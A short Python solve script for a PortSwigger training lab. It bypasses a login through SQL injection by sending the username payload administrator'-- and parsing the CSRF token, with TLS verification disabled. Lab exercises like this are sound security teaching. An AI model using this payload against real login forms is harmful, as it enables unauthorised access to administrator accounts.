#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection vulnerability allowing login bypass.
Injects administrator'-- as username to bypass password check and log in as administrator.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def get_csrf(session: requests.Session, lab_host: str) -> str:
    resp = session.get(f"https://{lab_host}/login", verify=False)
    match = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    return match.group(1) if match else ""


def exploit(lab_host: str) -> None:
    session = requests.Session()
    csrf = get_csrf(session, lab_host)
    resp = session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf, "username": "administrator'--", "password": "x"},
        verify=False,
        allow_redirects=True,
    )
    if "Log out" in resp.text or "/my-account" in resp.url:
        print("[+] Logged in as administrator — lab solved.")
    else:
        print(f"[-] Login may have failed. Status: {resp.status_code}")


def main():
    parser = argparse.ArgumentParser(description="SQLi login bypass via username comment injection")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()
    exploit(args.lab_host)


if __name__ == "__main__":
    main()
